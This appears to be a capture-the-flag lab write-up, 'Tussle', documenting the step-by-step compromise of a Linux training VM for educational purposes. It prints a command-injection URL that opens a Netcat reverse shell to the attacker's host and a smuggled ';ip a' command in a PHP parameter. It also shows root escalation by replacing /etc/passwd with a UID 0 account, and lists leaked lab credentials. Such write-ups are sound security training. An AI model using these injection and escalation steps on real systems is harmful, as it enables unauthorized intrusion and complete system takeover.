# TUSSLE – Cybersecurity Lab

## 📌 Overview

Tussle is a hands-on Linux penetration testing lab focused on network enumeration, web application analysis, hidden directory discovery, Base64 decoding, credential discovery, Local File Inclusion (LFI), command injection, reverse shell exploitation, Linux privilege enumeration, and privilege escalation through misconfigured sudo permissions.

The objective was to identify exposed services, discover hidden information within JavaScript source code, decode Base64-encoded data to identify a hidden directory, enumerate sensitive files, discover usernames and passwords, exploit a vulnerable PHP parameter to execute system commands, establish a reverse shell as the `www-data` user, obtain SSH access as `kushak`, identify unrestricted sudo permissions, modify `/etc/passwd`, create a root-privileged user, and obtain root access.

## 🎯 Objectives

- Identify open ports and running services.
- Perform network enumeration using Nmap.
- Enumerate hidden files using DirBuster.
- Analyze JavaScript source code for hidden information.
- Identify Base64-encoded strings.
- Decode Base64 data to discover hidden directory names.
- Enumerate hidden web directories using DIRB.
- Identify PHP files and sensitive text files.
- Discover usernames and passwords from users.txt.
- Analyze vulnerable PHP parameters.
- Identify Local File Inclusion (LFI) and command injection behavior.
- Execute operating system commands through a vulnerable web parameter.
- Establish a reverse shell using Netcat.
- Obtain initial access as the www-data user.
- Enumerate Linux users through /etc/passwd.
- Reuse discovered credentials for SSH authentication.
- Obtain shell access as the kushak user.
- Enumerate sudo privileges using sudo -l.
- Identify unrestricted root sudo permissions.
- Prepare a modified /etc/passwd file.
- Generate a SHA-512 password hash using OpenSSL.
- Transfer the modified passwd file using a Python HTTP server.
- Replace the original /etc/passwd file.
- Create a root-equivalent user with UID/GID 0.
- Obtain root access.
- Retrieve the final flag.

## 🖥️ Lab Information

| Detail | Information |
|---|---|
| Machine Name | Tussle |
| Hostname | Tussle |
| Target IP | 10.0.0.181 |
| Operating System | Linux |
| Domain | N/A |
| Initial Discovered Credentials | kushak:aW60aGVdcg |
| Additional Created Credentials | kiran:kiran |
| ICMP Response | Yes |
| Firewall | Yes |
| Initially Identified Open Port | 80 |
| Web Server | Apache 2.4.38 (Debian) |
| Web Application | Custom PHP Application |
| Hidden JavaScript File | foo.js |
| Hidden Directory | /floatingintheether/ |
| Sensitive File | users.txt |
| Vulnerable PHP File | testing.php |
| Vulnerability | LFI / Command Injection |
| Initial Access | Netcat Reverse Shell |
| Initial User | www-data |
| Intermediate User | kushak |
| SSH Access | kushak |
| Privilege Escalation | Passwordless Sudo |
| Modified System File | /etc/passwd |
| Password Hash Algorithm | SHA-512 |
| Privileged User Created | kiran |
| Final Access | Root |
| Final Flag | 26fb4c4fe3447b824662fd3bdde8933d |

## 🛠️ Tools Used

- Nmap – Network and port scanning
- DirBuster – Web directory enumeration
- DIRB – Hidden directory and file discovery
- Browser – Web application analysis
- Base64 – Decoding hidden information
- Curl – HTTP request testing
- Netcat – Reverse shell listener
- SSH – Remote system access
- Linux Commands – User and system enumeration
- sudo -l – Sudo privilege enumeration
- OpenSSL – SHA-512 password hash generation
- Python HTTP Server – File hosting and transfer
- Wget – File downloading
- /etc/passwd – Linux account management
- Bash – Shell access and privilege verification

## 🔍 Methodology

### 1. Network Enumeration – Nmap

Started with an Nmap scan against the target to identify open ports and running services.

```bash
nmap 10.0.0.181
```

The scan identified one open TCP port:

| Port | Service |
|---|---|
| 80 | HTTP |

Service information:

- Web Server: Apache
- Version: 2.4.38
- Operating System Identification: Debian

Finding:

- Only port 80 was identified as open during the initial scan.
- The default Apache web server page was displayed.
- The web application was selected as the primary attack surface.

### 2. Web Directory Enumeration – DirBuster

Accessed the target web application:

```text
http://10.0.0.181
```

The website displayed the default Apache2 Debian page.

Performed directory enumeration using DirBuster.

Finding:

A hidden JavaScript file named:

```text
foo.js
```

was discovered.

The file was selected for further source code analysis because it could contain hidden application information.

### 3. JavaScript Source Code Analysis

Opened the discovered JavaScript file:

```text
http://10.0.0.181/foo.js
```

Inspected the source code and identified a Base64-encoded string.

The script contained a function named:

```javascript
function generate_secret()
```

The function performed multiple encoding operations on a string.

Finding:

- A hidden Base64-encoded value was identified.
- The encoded value required decoding to discover its actual content.

### 4. Base64 Decoding – Hidden Directory Discovery

Analyzed the encoding operations used in the JavaScript function.

Reversed the encoding process to recover the hidden text.

The decoded result was:

```text
floatingintheether
```

This string appeared to represent a hidden directory on the web server.

Accessed the discovered path:

```text
http://10.0.0.181/floatingintheether/
```

Finding:

The server returned:

```text
403 Forbidden
```

This indicated that the directory existed but direct directory access was restricted.

### 5. Hidden Directory Enumeration – DIRB

Performed a targeted directory scan against the discovered path.

Executed:

```bash
dirb http://10.0.0.181/floatingintheether -x .php,.txt,.html,.bak,.conf
```

The scan identified two important files:

| File | Description |
|---|---|
| testing.php | PHP application script |
| users.txt | File containing usernames and passwords |

Finding:

The hidden directory contained a PHP script and a sensitive text file.

Both files were selected for further investigation.

### 6. PHP Application Analysis – testing.php

Accessed the discovered PHP file:

```text
http://10.0.0.181/floatingintheether/testing.php
```

The application displayed the following message:

```text
Please specify the name of the file with filename parameter to delete
```

This indicated that the PHP application expected a parameter named:

```text
filename
```

The parameter appeared to control a file operation.

Further testing was required to identify whether the parameter was vulnerable.

### 7. Credential Discovery – users.txt

Accessed the discovered users.txt file:

```text
http://10.0.0.181/floatingintheether/users.txt
```

The file contained multiple usernames and associated passwords.

Important discovered credentials:

```text
Jenny: ExYyprD
Matt: XmBGD385
John: stG4ZUM4mF
Kevin: 2d69hn
Robby: PMn8J3L
Larry: hNFV2kZN
Harry: R4eCSFL
Jack: Zddqnmv9C5J
Karan: QnnV2Zev4E
Stanley: vTHNNZu4MZL
Kushak: aW60aGVdcg
Peter: bLWpUmYpe3
Corry: Pkj8d2d2n
Sandra: 2Yk2mWgE4
```

Finding:

- Multiple usernames and passwords were exposed.
- The `kushak` credentials were identified for further authentication testing.
- The discovered credentials later provided SSH access.

### 8. Vulnerability Identification – LFI and Command Injection

Further investigated the `testing.php` filename parameter.

The report identified Local File Inclusion (LFI) behavior and demonstrated that the parameter also allowed command chaining.

The following URL was used to test command execution:

```text
http://10.0.0.181/floatingintheether/testing.php?filename=users.txt;ip a
```

The semicolon was used to separate the filename value from an additional operating system command.

The command:

```bash
ip a
```

returned network interface information from the target.

Finding:

- The vulnerable PHP parameter accepted command chaining.
- Operating system commands could be executed through the web request.
- The vulnerability provided a path to remote command execution.

### 9. Reverse Shell Exploitation – Netcat

Used the identified command injection vulnerability to establish a reverse shell connection.

The attacking machine IP was:

```text
10.0.0.68
```

The listening port was:

```text
1234
```

Started a Netcat listener:

```bash
nc -lvnp 1234
```

Triggered the reverse connection through the vulnerable PHP parameter:

```text
http://10.0.0.181/floatingintheether/testing.php?filename=users.txt;nc -e /bin/bash 10.0.0.68 1234
```

Finding:

- The target executed the Netcat command.
- A reverse connection was received by the attacking machine.
- Successfully obtained remote shell access.

### 10. Initial Shell Access – www-data

After the reverse connection was established, investigated the current user context.

Executed:

```bash
whoami
```

Output:

```text
www-data
```

Finding:

- Successfully obtained shell access as the Apache web server user.
- The initial shell had limited privileges.
- Further Linux user and privilege enumeration was required.

### 11. Linux User Enumeration – /etc/passwd

Inspected the system's local user account configuration.

Executed:

```bash
cat /etc/passwd
```

Finding:

A local user named:

```text
kushak
```

was identified.

The username matched an account discovered earlier in users.txt.

The previously discovered credentials were selected for SSH authentication.

### 12. SSH Authentication – kushak

Used the discovered username and password to switch to the kushak account.

The report shows the following command:

```bash
su kushak
```

Provided the recovered password:

```text
aW60aGVdcg
```

Successfully obtained access as the kushak user.

The report also documents SSH authentication using the same credentials.

Finding:

- Successfully authenticated as kushak.
- Obtained a higher-privileged user context.
- Continued privilege enumeration.

### 13. Sudo Privilege Enumeration

Investigated the sudo permissions available to the kushak user.

Executed:

```bash
sudo -l
```

Finding:

The sudo configuration allowed the kushak user to execute all commands as root without requiring a password.

The important permission was:

```text
(ALL : ALL) ALL
```

This represented unrestricted root-level sudo access.

The misconfiguration provided a direct path to complete system compromise.

### 14. Password Hash Generation – OpenSSL

Prepared a modified copy of the Linux `/etc/passwd` file on the attacking machine.

The objective was to create an additional user with root-equivalent privileges.

Generated a SHA-512 password hash using OpenSSL:

```bash
openssl passwd -6 "kiran"
```

The generated password hash was included in the new user entry.

The new account was configured with:

| Parameter | Value |
|---|---|
| Username | kiran |
| Password | kiran |
| UID | 0 |
| GID | 0 |
| Home Directory | /home/kushak |
| Login Shell | /bin/bash |

Setting UID and GID to 0 provided root-equivalent privileges.

### 15. Modified passwd File Hosting – Python HTTP Server

Started a Python HTTP server on the attacking machine to host the modified passwd file.

Executed:

```bash
python -m http.server 80
```

The file was made available through:

```text
http://10.0.0.71/passwd
```

Finding:

- The modified passwd file was successfully hosted.
- The target could retrieve the file through HTTP.
- The file was prepared for replacement of the original system account file.

### 16. Modified passwd File Download – Wget

Used Wget from the target machine to download the modified passwd file.

Executed:

```bash
wget http://10.0.0.71/passwd
```

Finding:

- Successfully connected to the attacking machine.
- Downloaded the modified passwd file.
- Saved the file locally on the target.

### 17. Privilege Escalation – /etc/passwd Modification

Used the kushak user's unrestricted sudo permissions to replace the original system password file.

Executed:

```bash
sudo mv passwd /etc/passwd
```

Explanation:

- `sudo` executes the operation with root privileges.
- `mv` moves the downloaded file.
- `/etc/passwd` is the destination system account file.

Finding:

- The original `/etc/passwd` file was replaced.
- The newly created kiran account was added.
- The new account was configured with UID/GID 0.

### 18. Root Access Through the New User

Switched to the newly created account:

```bash
su kiran
```

Provided the configured password:

```text
kiran
```

Because the account had UID/GID 0, it provided root-equivalent privileges.

Verified the current user:

```bash
whoami
```

Output:

```text
root
```

Successfully obtained root access to the target machine.

## POST-EXPLOITATION

### 19. Final Flag Discovery

After obtaining root access, navigated to the root user's home directory.

```bash
cd /root
```

Listed the available files:

```bash
ls
```

Discovered:

```text
flag.txt
```

Retrieved the final flag:

```bash
cat flag.txt
```

**Final Flag:**

```text
26fb4c4fe3447b824662fd3bdde8933d
```

The final flag was successfully retrieved.

## 📸 Screenshots

Recommended evidence to include in the GitHub repository:

1. Nmap port scan.
2. Apache default webpage.
3. DirBuster directory enumeration.
4. Discovered foo.js file.
5. JavaScript source code analysis.
6. Base64 decoding process.
7. Hidden floatingintheether directory.
8. DIRB targeted directory enumeration.
9. testing.php discovery.
10. users.txt discovery.
11. Extracted usernames and passwords.
12. PHP filename parameter testing.
13. Command injection using ip a.
14. Netcat reverse shell listener.
15. Successful reverse shell connection.
16. Initial www-data access.
17. /etc/passwd enumeration.
18. Kushak user discovery.
19. SSH authentication as kushak.
20. Sudo privilege enumeration.
21. Unrestricted root sudo permission.
22. OpenSSL SHA-512 password hash generation.
23. Modified passwd file preparation.
24. Python HTTP server.
25. Wget file download.
26. /etc/passwd replacement.
27. New kiran user verification.
28. Root access verification.
29. Final flag discovery.

## 📚 Key Skills Demonstrated

- Network Enumeration
- Nmap Port Scanning
- Web Application Enumeration
- DirBuster
- DIRB
- JavaScript Source Code Analysis
- Base64 Decoding
- Hidden Directory Discovery
- PHP Application Analysis
- Sensitive Information Discovery
- Credential Enumeration
- Local File Inclusion Analysis
- Command Injection
- Remote Command Execution
- Netcat Reverse Shell
- Linux User Enumeration
- /etc/passwd Analysis
- SSH Authentication
- Credential Reuse Analysis
- Sudo Permission Enumeration
- OpenSSL
- SHA-512 Password Hashing
- Python HTTP Server
- Wget
- Linux Account Management
- UID/GID Analysis
- Linux Privilege Escalation
- Root Access Verification
- Post-Exploitation
- Security Documentation

## ⚠️ Security Findings

| Finding | Security Impact |
|---|---|
| Exposed JavaScript source code containing encoded information | May disclose hidden application paths. |
| Exposed hidden directory | May reveal sensitive application resources. |
| Publicly accessible users.txt | Exposes usernames and passwords. |
| Vulnerable PHP filename parameter | May allow unauthorized file operations. |
| Command injection through PHP parameter | Allows arbitrary operating system command execution. |
| Reverse shell execution through web application | Provides unauthorized remote system access. |
| Credential reuse | Allows discovered credentials to be reused for SSH authentication. |
| Unrestricted sudo permissions | Allows complete root privilege escalation. |
| Insecure modification of /etc/passwd | Allows creation of unauthorized root-equivalent accounts. |

## ⚠️ Disclaimer

This project was performed in a controlled cybersecurity training environment for educational purposes.

All security testing should be conducted only on systems you own or have explicit authorization to assess.

## 👨‍💻 Author

**Kiran Ginjupalli**

Aspiring Cybersecurity Professional | VAPT | Linux Security
